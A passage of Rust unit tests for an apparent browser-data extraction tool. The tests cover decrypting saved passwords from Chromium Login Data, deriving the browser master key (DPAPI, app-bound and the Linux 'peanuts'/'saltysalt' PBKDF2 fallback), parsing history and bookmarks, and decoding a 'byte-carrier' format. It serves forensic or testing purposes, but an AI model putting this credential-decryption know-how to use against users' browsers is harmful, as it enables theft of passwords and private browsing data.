                "INSERT INTO logins VALUES ('https://lnx.example', 'bob', ?1)",
                rusqlite::params![blob],
            )
            .unwrap();
        }
        let bytes = fs::read(&db).unwrap();
        let _ = fs::remove_dir_all(&dir);

        let rows = parse_login_data(&bytes, Some(&key)).unwrap();
        assert_eq!(rows[0]["password"], "linuxpw");
    }

    #[test]
    fn history_parse_chromium_and_firefox() {
        for (ddl, insert, expect_schema) in [
            (
                "CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER);",
                "INSERT INTO urls (url, title, visit_count, last_visit_time) VALUES ('https://a.example', 'A', 5, 12345);",
                "chromium",
            ),
            (
                "CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_date INTEGER, hidden INTEGER);",
                "INSERT INTO moz_places (url, title, visit_count, last_visit_date, hidden) VALUES ('https://b.example', 'B', 2, 999, 0);",
                "firefox",
            ),
        ] {
            let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
            fs::create_dir_all(&dir).unwrap();
            let db = dir.join("h.db");
            {
                let conn = rusqlite::Connection::open(&db).unwrap();
                conn.execute_batch(ddl).unwrap();
                conn.execute_batch(insert).unwrap();
            }
            let bytes = fs::read(&db).unwrap();
            let _ = fs::remove_dir_all(&dir);
            let out = parse_history(&bytes).unwrap();
            assert_eq!(out["schema"], expect_schema);
            assert_eq!(out["rows"].as_array().unwrap().len(), 1);
        }
    }

    #[test]
    fn bookmarks_parse_chromium_json() {
        let json = serde_json::json!({
            "roots": {
                "bookmark_bar": {
                    "name": "Bookmarks bar",
                    "type": "folder",
                    "children": [
                        {"name": "Admin", "type": "url", "url": "https://admin.internal"},
                        {"name": "Sub", "type": "folder", "children": [
                            {"name": "Wiki", "type": "url", "url": "https://wiki.internal"}
                        ]}
                    ]
                },
                "other": {"name": "Other", "type": "folder", "children": []}
            }
        });
        let out = parse_bookmarks(json.to_string().as_bytes()).unwrap();
        let rows = out.as_array().unwrap();
        assert_eq!(rows.len(), 2);
        assert_eq!(rows[0]["url"], "https://admin.internal");
        assert!(rows[1]["folder"].as_str().unwrap().ends_with("/Sub"));
    }

    #[test]
    fn bookmarks_parse_firefox_places() {
        let dir = std::env::temp_dir().join(format!("rcm_test_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let db = dir.join("places.sqlite");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch(
                "CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT);
                 CREATE TABLE moz_bookmarks (id INTEGER PRIMARY KEY, type INTEGER, fk INTEGER, parent INTEGER, title TEXT);
                 INSERT INTO moz_places (id, url) VALUES (1, 'https://ff.example');
                 INSERT INTO moz_bookmarks (id, type, fk, parent, title) VALUES
                    (10, 2, NULL, 0, 'Toolbar'),
                    (11, 1, 1, 10, 'FFSite');",
            )
            .unwrap();
        }
        let bytes = fs::read(&db).unwrap();
        let _ = fs::remove_dir_all(&dir);
        let out = parse_bookmarks(&bytes).unwrap();
        assert_eq!(out[0]["name"], "FFSite");
        assert_eq!(out[0]["url"], "https://ff.example");
        assert_eq!(out[0]["folder"], "Toolbar");
    }

    // ── Master key from Local State ─────────────────────────────────────────

    #[test]
    fn masterkey_bad_json_and_windows_blob() {
        let e = masterkey_from_local_state("not json").unwrap_err();
        assert!(e.contains("JSON parse failed"));

        // A DPAPI-wrapped key on a non-Windows host must fail honestly.
        #[cfg(not(target_os = "windows"))]
        {
            let fake = BASE64.encode(b"DPAPIwrapped-blob-here");
            let json = format!("{{\"os_crypt\":{{\"encrypted_key\":\"{}\"}}}}", fake);
            let e = masterkey_from_local_state(&json).unwrap_err();
            assert!(e.contains("DPAPI"));
        }
    }

    #[test]
    fn masterkey_app_bound_is_honest() {
        let fake = BASE64.encode(b"APPBsomething");
        let json = format!("{{\"os_crypt\":{{\"app_bound_encrypted_key\":\"{}\"}}}}", fake);
        #[cfg(not(target_os = "windows"))]
        {
            let e = masterkey_from_local_state(&json).unwrap_err();
            assert!(e.contains("app-bound"));
        }
        #[cfg(target_os = "windows")]
        {
            // DPAPI may or may not succeed on the fake blob; both outcomes
            // are acceptable, but an error must mention app-bound.
            if let Err(e) = masterkey_from_local_state(&json) {
                assert!(e.contains("app-bound"));
            }
        }
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn masterkey_linux_pbkdf2_fallback() {
        // No os_crypt section: Linux fallback is the keyring PBKDF2 key.
        let key = masterkey_from_local_state("{}").unwrap();
        let mut expect = [0u8; 16];
        pbkdf2::pbkdf2_hmac::<sha1::Sha1>(b"peanuts", b"saltysalt", 1, &mut expect);
        assert_eq!(key, expect.to_vec());
    }

    // ── Byte-carrier decoding ───────────────────────────────────────────────

    #[test]
    fn carrier_decodes_both_encodings() {
        assert_eq!(decode_carrier("aGVsbG8=").unwrap(), b"hello");
        assert_eq!(decode_carrier("hex:68656c6c6f").unwrap(), b"hello");
        assert_eq!(decode_carrier("b64:aGVsbG8=").unwrap(), b"hello");
        assert_eq!(decode_carrier("68656c6c6f").unwrap(), b"hello"); // plain hex fallback
        assert!(decode_carrier("!!!not-either!!!").is_err());
    }
}
